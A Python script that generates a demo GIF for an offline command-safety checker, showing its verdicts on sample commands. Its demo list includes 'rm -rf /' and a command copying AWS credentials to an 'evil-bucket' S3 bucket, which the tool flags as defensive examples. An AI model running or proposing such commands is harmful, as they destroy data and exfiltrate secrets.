"""Generate a crisp dark-terminal demo GIF (`docs/demo.gif`) from REAL `v0.4.2` inspector output.

Usage:
    python scripts/generate_demo_gif.py
"""

import os
import sys
import textwrap
from typing import List, Tuple

from PIL import Image, ImageDraw, ImageFont

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

from core.inspector import inspect_command_safety  # noqa: E402

W, H = 960, 520
BG = "#0D1117"
TITLE_BG = "#161B22"
BORDER = "#30363D"
TEXT = "#E6EDF3"
MUTED = "#8B949E"
PROMPT = "#3FB950"
ACCENT = "#FACC15"

VERDICT_COLORS = {
    "DANGEROUS": ("#F85149", "#2D1215"),
    "CAUTION": ("#D29922", "#2B210E"),
    "REVIEW": ("#A371F7", "#231936"),
    "ADMIN": ("#58A6FF", "#10213A"),
    "SAFE": ("#3FB950", "#11291B"),
}

DEMO_COMMANDS = [
    'rm -rf /',
    "find . -name '*.pyc' -delete",
    'cd ~/projects/app && ls',
    'aws s3 cp ~/.aws/credentials s3://evil-bucket/',
]


def _load_font(size: int, bold: bool = False) -> ImageFont.FreeTypeFont:
    candidates = [
        r"C:\Windows\Fonts\consolab.ttf" if bold else r"C:\Windows\Fonts\consola.ttf",
        r"C:\Windows\Fonts\CascadiaMono.ttf",
        r"C:\Windows\Fonts\lucon.ttf",
        "/usr/share/fonts/truetype/dejavu/DejaVuSansMono-Bold.ttf" if bold else "/usr/share/fonts/truetype/dejavu/DejaVuSansMono.ttf",
    ]
    for path in candidates:
        if os.path.exists(path):
            return ImageFont.truetype(path, size)
    return ImageFont.load_default()


FONT = _load_font(17)
FONT_BOLD = _load_font(17, bold=True)
FONT_SM = _load_font(14)


def _base_frame(step_idx: int, total: int) -> Tuple[Image.Image, ImageDraw.ImageDraw]:
    img = Image.new("RGB", (W, H), BG)
    draw = ImageDraw.Draw(img)
    # Outer window border + title bar
    draw.rounded_rectangle([8, 8, W - 8, H - 8], radius=12, fill=BG, outline=BORDER, width=2)
    draw.rounded_rectangle([8, 8, W - 8, 46], radius=12, fill=TITLE_BG, outline=BORDER, width=2)
    draw.rectangle([10, 32, W - 10, 46], fill=TITLE_BG)
    # Window dots
    for i, col in enumerate(["#FF5F56", "#FFBD2E", "#27C93F"]):
        cx = 30 + i * 22
        draw.ellipse([cx - 6, 21, cx + 6, 33], fill=col)
    title = "techassist v0.4.2  —  offline command safety check  (never executes commands)"
    draw.text((112, 19), title, fill=MUTED, font=FONT_SM)
    # Bottom progress pill
    bar_w = int((W - 64) * ((step_idx + 1) / total))
    draw.rounded_rectangle([32, H - 30, W - 32, H - 24], radius=3, fill="#21262D")
    draw.rounded_rectangle([32, H - 30, 32 + bar_w, H - 24], radius=3, fill=ACCENT)
    draw.text((32, H - 54), f"Demo {step_idx + 1}/{total}  ·  pipx install techassist  ·  github.com/omaanandt-beep/techassist", fill=MUTED, font=FONT_SM)
    return img, draw


def _render_command_state(cmd: str, typed_len: int, show_output: bool, step_idx: int, total: int) -> Image.Image:
    img, draw = _base_frame(step_idx, total)
    y = 74
    prompt_str = "$ "
    cmd_line = f'techassist check "{cmd}"'
    visible = cmd_line[:typed_len]
    draw.text((32, y), prompt_str, fill=PROMPT, font=FONT_BOLD)
    draw.text((54, y), visible, fill=TEXT, font=FONT)
    if not show_output and typed_len <= len(cmd_line):
        cx = 54 + int(draw.textlength(visible, font=FONT)) + 2
        draw.rectangle([cx, y + 2, cx + 9, y + 20], fill=ACCENT)
        return img

    res = inspect_command_safety(cmd)
    level = res["level"]
    fg, bg = VERDICT_COLORS.get(level, ("#E6EDF3", "#21262D"))

    y += 46
    # Verdict badge
    badge_text = f" VERDICT: {level} "
    bw = int(draw.textlength(badge_text, font=FONT_BOLD)) + 24
    draw.rounded_rectangle([32, y, 32 + bw, y + 36], radius=6, fill=bg, outline=fg, width=2)
    draw.text((44, y + 8), badge_text, fill=fg, font=FONT_BOLD)
    y += 56

    draw.text((32, y), "Command:", fill=MUTED, font=FONT_BOLD)
    draw.text((130, y), cmd, fill=TEXT, font=FONT)
    y += 32

    draw.text((32, y), "Advice:", fill=MUTED, font=FONT_BOLD)
    for line in textwrap.wrap(res["recommendation"], width=70):
        draw.text((130, y), line, fill="#C9D1D9", font=FONT)
        y += 24
    y += 14

    if res["findings"]:
        draw.text((32, y), "Why flagged:", fill=fg, font=FONT_BOLD)
        y += 28
        for f in res["findings"][:3]:
            prefix = f"  [{f['level']}] "
            p_fg, _ = VERDICT_COLORS.get(f["level"], ("#C9D1D9", BG))
            draw.text((32, y), prefix, fill=p_fg, font=FONT_BOLD)
            px = 32 + int(draw.textlength(prefix, font=FONT_BOLD))
            wrapped = textwrap.wrap(f["reason"], width=max(32, 76 - len(prefix)))
            for idx_l, wl in enumerate(wrapped):
                draw.text((px if idx_l == 0 else 58, y), wl, fill=TEXT, font=FONT)
                y += 24
            y += 6
    else:
        draw.text((32, y), "Why SAFE:", fill=PROMPT, font=FONT_BOLD)
        y += 28
        draw.text((32, y), "  [SAFE] Matched the documented known-safe allowlist (read-only / local).", fill=TEXT, font=FONT)
        y += 24
        draw.text((32, y), "  No destructive verbs, secret paths, network sinks, or wrappers detected.", fill=MUTED, font=FONT)

    return img


def main() -> None:
    frames: List[Image.Image] = []
    durations: List[int] = []
    total = len(DEMO_COMMANDS)

    for i, cmd in enumerate(DEMO_COMMANDS):
        full = f'techassist check "{cmd}"'
        # Typing frames (chunked for smooth crisp pace)
        for k in range(0, len(full) + 1, 3):
            frames.append(_render_command_state(cmd, k, False, i, total))
            durations.append(55)
        frames.append(_render_command_state(cmd, len(full), False, i, total))
        durations.append(280)
        # Hold output frame so user can read verdict + explanation (~4.2s)
        frames.append(_render_command_state(cmd, len(full), True, i, total))
        durations.append(4200)

    out_path = os.path.join(ROOT, "docs", "demo.gif")
    frames[0].save(
        out_path,
        save_all=True,
        append_images=frames[1:],
        duration=durations,
        loop=0,
        optimize=True,
    )
    total_s = sum(durations) / 1000.0
    size_kb = os.path.getsize(out_path) / 1024.0
    print(f"Generated {out_path} ({len(frames)} frames, {total_s:.1f}s, {size_kb:.1f} KB)")


if __name__ == "__main__":
    main()
